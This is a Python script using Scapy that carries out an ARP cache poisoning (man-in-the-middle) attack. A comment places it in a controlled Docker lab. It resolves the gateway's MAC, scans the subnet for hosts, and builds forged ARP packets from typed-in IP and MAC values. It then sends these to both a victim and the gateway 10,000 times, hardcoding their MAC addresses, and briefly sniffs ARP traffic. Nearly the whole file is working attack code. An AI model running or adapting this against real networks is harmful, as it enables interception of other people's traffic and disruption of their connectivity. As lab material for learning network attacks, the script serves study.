from scapy.all import *

#Discover the GAteways IP and MAC:
gateway_ip = conf.route.route("0.0.0.0") # This returns the interface, outgoing IP and the gateway IP.
ip = gateway_ip[2]

#We now use the discovered IP to get the MAC address of the gateway
#This function works by sending an ARP request to the gateways IP address. 
# The Gateway will respond with its MAC address.
def get_mac(ip):
    arp_request = ARP(pdst = ip)
    broadcast = Ether(dst = "ff:ff:ff:ff:ff:ff")
    answered = srp(broadcast/arp_request, timeout = 2, verbose = False)[0]
    print(answered[0][1].hwsrc) #this will print the MAC address of the gateway
    return answered

# The MAC address of the gateway is stored in the mac variable
mac = get_mac(ip)

# At this point, we have the gateway's IP and MAC address. We can now use this information to create ARP packets to poison the ARP cache of the victim and the gateway.
# The IP is in the ip variable, and the MAC is returned by get_mac(ip), stored in mac variable.
# We now will find the IP and MAC address of the victim. 
# we do this using the get_victim_ip_and_mac function, which works in simmilar fassion to get_mac function.


def get_victim_ip_and_mac(subnet="10.10.10.0/24"): # Here we use the subnet of the controlled docker environment
    arp_request = ARP(pdst = subnet) # Make a request to the subnet
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff") # Broadcast the request to all devices in the subnet
    answered = srp(broadcast/arp_request, timeout=2, verbose=False)
    hosts = []
    for sent, received in answered[0]:
        hosts.append({'ip': received.psrc, 'mac': received.hwsrc})
    return hosts # Store all IP and MACs in hosts and return it. 

#print(get_victim_ip_and_mac("10.10.10.0/24")) #this will print the IP and MAC address of the victim
t = get_victim_ip_and_mac("10.10.10.0/24") #this will store the IP and MAC address of the victim in t variable.
print(t[0]['ip'])

#Creating Ethernet packet:
ether = Ether(dst="fa:ec:7c:b8:bf:59") # this has the victims MAC address hardcoded
ether2 = Ether(dst="42:a9:20:cf:62:7b") # this has the gateway's MAC address hardcoded

#Creating ARP packet function
def createPacket():
    psrc = input("input IP of the victims or gateways intended destination: ")
    hwsrc = input("input your own MAC address: ")
    pdst = input("Input either the victims IP or gateways IP address: ")
    hwdst= input("Input either the victims MAC or gateways MAC address: ")
    return (psrc, hwsrc, pdst, hwdst) 

#assigning a packet to a variable, this is for the victim poisoning
pd = createPacket()
#this is for the gateway poisoning, you can change the pdst and hwdst to the gateway's IP and MAC address respectively.
pdg = createPacket()


# here the packet means: it is a request, with all the ip's and MAC addresses of the sender and the destination. The destination is the victim's IP address and MAC address. The source is the attacker's IP address and MAC address.   
arp = ARP(op = 1, psrc=pd[0], hwsrc=pd[1], pdst=pd[2], hwdst=pd[3]) # Replace ip address here with the correct destination
arp2 = ARP(op = 1, psrc=pdg[0], hwsrc=pdg[1], pdst=pdg[2], hwdst=pdg[3]) # Replace ip address here with the correct destination

#create the packet
packet = ether / arp #(creating the packet for the victim)
packet2 = ether2 / arp2 #(creating the packet for the gateway)


packet.show()
packet2.show()

for i in range(10000):
    sendp(packet) 
    sendp(packet2)  
    if i == 20:
        packets = sniff(filter="arp", count = 10, timeout = 3)
        packets.summary()






